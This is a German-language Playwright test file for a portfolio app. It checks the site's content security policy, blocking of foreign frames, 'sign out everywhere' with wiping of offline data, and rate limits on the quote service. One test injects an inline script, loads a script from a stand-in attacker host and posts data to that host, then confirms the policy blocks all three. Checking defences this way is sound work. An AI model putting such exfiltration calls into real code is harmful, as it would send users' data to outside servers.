/** 5.12: Regeln der Seite, fremde Rahmen, überall abmelden, Mengengrenzen */
import { expect, test, type Page } from '@playwright/test'

let n = 0
const PASS = 'ein-langes-passwort'
const sql = async (page: Page, q: string) => (await page.request.post('/__sql', { data: { sql: q } })).json()
const goto = (page: Page, hash: string) => page.evaluate(h => { location.hash = '#/' + h }, hash)
const nav = (page: Page) => page.getByRole('navigation', { name: 'Hauptnavigation' })
async function login(page: Page, email = '') {
  const create = !email; email ||= `s${Date.now()}${n++}@test.de`
  await page.goto('/'); if (create) await page.getByRole('button', { name: 'Konto anlegen' }).click()
  await page.getByLabel('E-Mail').fill(email); await page.getByRole('textbox', { name: /^Passwort/ }).fill(PASS)
  await page.getByRole('button', { name: create ? 'Konto anlegen' : 'Anmelden', exact: true }).click(); await expect(nav(page)).toBeVisible()
  return email
}
const seed = (page: Page, email: string) => sql(page, `with u as (select id from auth.users where email='${email}'), s as (insert into public.securities (user_id,symbol,name,currency) select id,'SAP.DE','SAP SE','EUR' from u returning id, user_id) insert into public.transactions (id,user_id,security_id,kind,trade_date,quantity,price,currency,fx_rate) select gen_random_uuid(), user_id, id, 'buy', '2026-01-05', 10, 150, 'EUR', 1 from s returning 1 as ok`)
test.beforeEach(async ({ page }) => { await page.request.post('/__mock', { data: { cut: false, down: false, fxDown: false, mailDown: false, price: {}, clearCache: true } }) })

// Ohne Bildschirmfotos: Dafür fügt Playwright in WebKit selbst eine Formatierung ein, die der Schutz sperrt. Die übrigen Tests sehen über diese eine Meldung hinweg, hier zählt jeder Verstoß.
test('Fremder Code und fremde Server sind gesperrt, die App selbst meldet keinen Verstoß', async ({ page }) => {
  await page.addInitScript(() => { const w = window as unknown as { hits: string[] }; w.hits = []; document.addEventListener('securitypolicyviolation', e => w.hits.push(`${e.effectiveDirective} ${e.blockedURI}`)) })
  const hits = () => page.evaluate(() => (window as unknown as { hits: string[] }).hits)
  const email = await login(page); await seed(page, email); await page.reload(); await expect(page.locator('main')).toContainText(/2\.000,00\s€/)
  for (const h of ['portfolio', 'charts/SAP.DE', 'watchlist', 'watchlist/alarme', 'auswertung', 'auswertung/dividenden', 'auswertung/freibetrag', 'auswertung/bericht', 'depots', 'sparplaene', 'buchungen', 'import', 'einstellungen']) { await goto(page, h); await expect(page.locator('h1').first(), h).toBeVisible(); await page.waitForTimeout(150) }
  await page.getByRole('button', { name: 'Code einrichten' }).click(); await expect.poll(() => page.locator('img.qr').evaluate((i: HTMLImageElement) => i.naturalWidth)).toBeGreaterThan(0)
  expect(await hits()).toEqual([])
  // Angriff: eingeschleustes Skript, fremdes Skript, Senden an einen fremden Server
  const got = await page.evaluate(async () => {
    const w = window as unknown as { pwned?: number }
    const s = document.createElement('script'); s.textContent = 'window.pwned = 1'; document.body.append(s)
    const x = document.createElement('script'); x.src = 'https://boese.example/x.js'; document.body.append(x)
    const sent = await fetch('https://boese.example/klau', { method: 'POST', body: 'x', mode: 'no-cors' }).then(() => true, () => false)
    await new Promise(ok => setTimeout(ok, 300)); return { pwned: w.pwned ?? 0, sent }
  })
  expect(got).toEqual({ pwned: 0, sent: false }); const after = (await hits()).join('\n'); expect(after).toContain('script-src'); expect(after).toContain('connect-src')
})

test('In einem fremden Rahmen startet StockWatch nicht', async ({ page }) => {
  await login(page)
  await page.route('**/fremd.html', r => r.fulfill({ contentType: 'text/html', body: '<h1>Fremde Seite</h1><iframe src="/" width="900" height="600"></iframe>' })); await page.goto('/fremd.html')
  const f = page.frameLocator('iframe'); await expect(f.getByText('nicht innerhalb anderer Seiten')).toBeVisible(); await expect(f.getByRole('link', { name: 'In eigenem Fenster öffnen' })).toBeVisible(); await expect(f.getByRole('navigation')).toHaveCount(0)
})

test('Überall abmelden: auch das andere Gerät verliert den Zugang und den gespeicherten Stand', async ({ page, browser }) => {
  const email = await login(page); await seed(page, email)
  await sql(page, `insert into public.push_subscriptions (user_id, endpoint, p256dh, auth) select id, 'https://web.push.apple.com/' || id, repeat('k', 87), repeat('a', 22) from auth.users where email = '${email}'`)
  const other = await browser.newContext(), p2 = await other.newPage(); await login(p2, email); await expect(p2.locator('main')).toContainText(/2\.000,00\s€/)
  await goto(page, 'einstellungen'); await page.getByRole('button', { name: 'Überall abmelden' }).click(); const d = page.getByRole('dialog'); await expect(d).toContainText('nach etwa einer Stunde'); await d.getByRole('button', { name: 'Abbrechen' }).click(); await expect(nav(page)).toBeVisible()
  await page.getByRole('button', { name: 'Überall abmelden' }).click(); await d.getByRole('button', { name: 'Überall abmelden' }).click(); await expect(page.getByRole('button', { name: 'Anmelden', exact: true })).toBeVisible()
  expect(await sql(page, `select 1 from public.push_subscriptions p join auth.users u on u.id = p.user_id where u.email = '${email}'`)).toEqual([])
  // Die Stunde ist um: Das andere Gerät muss seine Anmeldung erneuern, und das geht nicht mehr.
  await p2.evaluate(() => { const k = Object.keys(localStorage).find(x => x.endsWith('-auth-token'))!, s = JSON.parse(localStorage.getItem(k)!); s.expires_at = 1000; localStorage.setItem(k, JSON.stringify(s)) }); await p2.reload()
  await expect(p2.getByRole('button', { name: 'Anmelden', exact: true })).toBeVisible(); await expect(p2.locator('body')).not.toContainText('SAP')
  await expect.poll(() => p2.evaluate(() => new Promise<number>(ok => { const r = indexedDB.open('stockwatch-offline', 1); r.onupgradeneeded = () => r.result.createObjectStore('stand', { keyPath: 'key' }); r.onsuccess = () => { const c = r.result.transaction('stand').objectStore('stand').count(); c.onsuccess = () => { r.result.close(); ok(c.result) } } }))).toBe(0)
  await other.close(); await login(page, email); await expect(page.locator('main')).toContainText(/2\.000,00\s€/) // Neu anmelden geht, Daten sind da
})

test('Ohne gespeicherte Anmeldung bleibt beim Start kein Depotstand auf dem Gerät', async ({ page }) => {
  const email = await login(page); await seed(page, email); await page.reload(); await expect(page.locator('main')).toContainText(/2\.000,00\s€/)
  const rows = () => page.evaluate(() => new Promise<number>(ok => { const r = indexedDB.open('stockwatch-offline', 1); r.onupgradeneeded = () => r.result.createObjectStore('stand', { keyPath: 'key' }); r.onsuccess = () => { const c = r.result.transaction('stand').objectStore('stand').count(); c.onsuccess = () => { r.result.close(); ok(c.result) } } }))
  await expect.poll(rows).toBeGreaterThan(0)
  // So sieht es aus, wenn der Anmeldedienst die abgelaufene Anmeldung schon verworfen hat, bevor die App zuhört.
  await page.addInitScript(() => { for (const k of Object.keys(localStorage)) if (k.endsWith('-auth-token')) localStorage.removeItem(k) }); await page.reload()
  await expect(page.getByRole('button', { name: 'Anmelden', exact: true })).toBeVisible(); await expect.poll(rows).toBe(0)
})
test('Überall abmelden ohne Verbindung: klare Meldung, nichts wird vorgetäuscht', async ({ page }) => {
  await login(page); await goto(page, 'einstellungen'); await page.getByRole('button', { name: 'Überall abmelden' }).click()
  await page.request.post('/__mock', { data: { cut: true } }); await page.getByRole('dialog').getByRole('button', { name: 'Überall abmelden' }).click()
  await expect(page.locator('.toasts')).toContainText('Keine Verbindung'); await expect(nav(page)).toBeVisible(); await page.request.post('/__mock', { data: { cut: false } })
})

test('Kursdienst: Grenze je Konto, Hinweis in der App, zu große Anfragen, ältere Datenbank', async ({ page }) => {
  const email = await login(page), token = () => page.evaluate(() => JSON.parse(localStorage.getItem('sb-127-auth-token')!).access_token as string)
  const ask = async (data: unknown) => (await page.request.post('/functions/v1/market', { data, headers: { Authorization: `Bearer ${await token()}` } })).status()
  const q = { action: 'quotes', symbols: ['SAP.DE'] }, me = `(select id from auth.users where email = '${email}')`
  expect(await ask(q)).toBe(200); expect(await ask({ ...q, x: 'y'.repeat(100_001) })).toBe(413)
  // zwei Minuten vorab füllen, damit ein Minutenwechsel den Test nicht stört
  await sql(page, `insert into public.market_usage select ${me}, date_trunc('minute', now()) + g * interval '1 minute', 300, 300 from generate_series(0, 1) g on conflict (user_id, slot) do update set calls = 300`)
  expect(await ask(q)).toBe(429)
  await goto(page, 'charts/BMW.DE'); await expect(page.locator('main')).toContainText('Bitte eine Minute warten')
  await sql(page, `delete from public.market_usage where user_id = ${me}`); expect(await ask(q)).toBe(200)
  await sql(page, 'alter function public.use_market(uuid, int) rename to use_market_weg'); try { expect(await ask(q)).toBe(200) } finally { await sql(page, 'alter function public.use_market_weg(uuid, int) rename to use_market') }
})
